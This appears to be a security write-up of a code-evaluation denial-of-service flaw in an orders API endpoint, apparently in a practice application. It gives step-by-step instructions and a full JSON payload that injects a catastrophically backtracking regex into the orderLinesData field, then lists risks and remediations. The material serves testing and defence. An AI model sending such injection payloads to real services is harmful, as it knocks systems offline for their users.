## methodology

### Steps followed
1. Login to the application as admin
2. Check for whoami request in network to get bearer token
3. Navigate to `/api-docs` and enter the bearer token in "Authorize"
4. Expand `POST/orders` and click on `Try it out`
5. Create a DoS (Denial of Service) payload: replace the `orderLinesData` value with `/((a+)+)b/.test('aaaaaaaaaaaaaaaaaaaaaaaaaaaaaa')`
 - The `/((a+)+)b/` asks  to group 'a' in all possible ways and then match a 'b' at the end, which is not present, causing catastrophic backtracking.
 - Full payload:
   ```json
    {
    "cid": "JS0815DE",
    "orderLines": [
      {
        "productId": 8,
        "quantity": 500,
        "customerReference": "PO0000001"
      }
    ],
    "orderLinesData": "/((a+)+)b/.test('aaaaaaaaaaaaaaaaaaaaaaaaaaaaaa')"
    }
   ```
6. The DoS payload causes catastrophic backtracking, exhausting server resources

### Techniques used
- **Remote Code Execution (RCE)**
- **Denial of Service (DoS)**
- **InsecureDeserialization**
- **Resource Exhaustion Attack**

### Tools used
- Web Browser
- Browser Console (F12)
- API documentation exploration

## vulnerabilities

### Vulnerability type
- **Denial of Service (DoS)**
- **Insufficient Input Validation**

### Affected components
- `/b2b/v2/orders` endpoint (POST method)
- `orderLinesData` parameter
- Regular expression evaluation engine

### Severity level
- **$$\color{#FF3838}{\text{Critical}}$$**: Successful RCE exploitation causing complete service denial through DoS attack

## risks

### Business impact
- **Complete service unavailability**: DoS attack successfully exhausts CPU resources making server unresponsive
- **Server compromise**: Successful RCE demonstrates ability to execute arbitrary code on server
- **Resource exhaustion**: Catastrophic backtracking consumes 100% CPU until timeout
- **Customer impact**: All users experience service outages during attack
- **Data breach potential**: Code execution capability allows access to sensitive data and credentials
- **Reputational damage**: Service downtime erodes customer trust and brand credibility

## actions

### Risk mitigation strategies
- Completely remove all dynamic code execution from production
- Implement strict input validation
- Deploy rate limiting specifically on `/b2b/v2/orders` endpoint
- Add web application firewall rules to detect and block DoS patterns

### Remediation fixes
- Enforce maximum string length limits for `orderLinesData`
- Whitelist allowed characters and patterns for order data
- Implement request throttling: max 10 orders per minute per authenticated user
- Add circuit breaker pattern to stop processing if CPU usage exceeds 80%

### Best security practices
- Never execute untrusted user input as code
- Implement multiple validation layers
- Use static code analysis tools to detect dangerous patterns
- Conduct regular pentest focusing on injection
- Monitor CPU usage patterns and set alerts for sustained high usage
- Implement proper authentication and authorization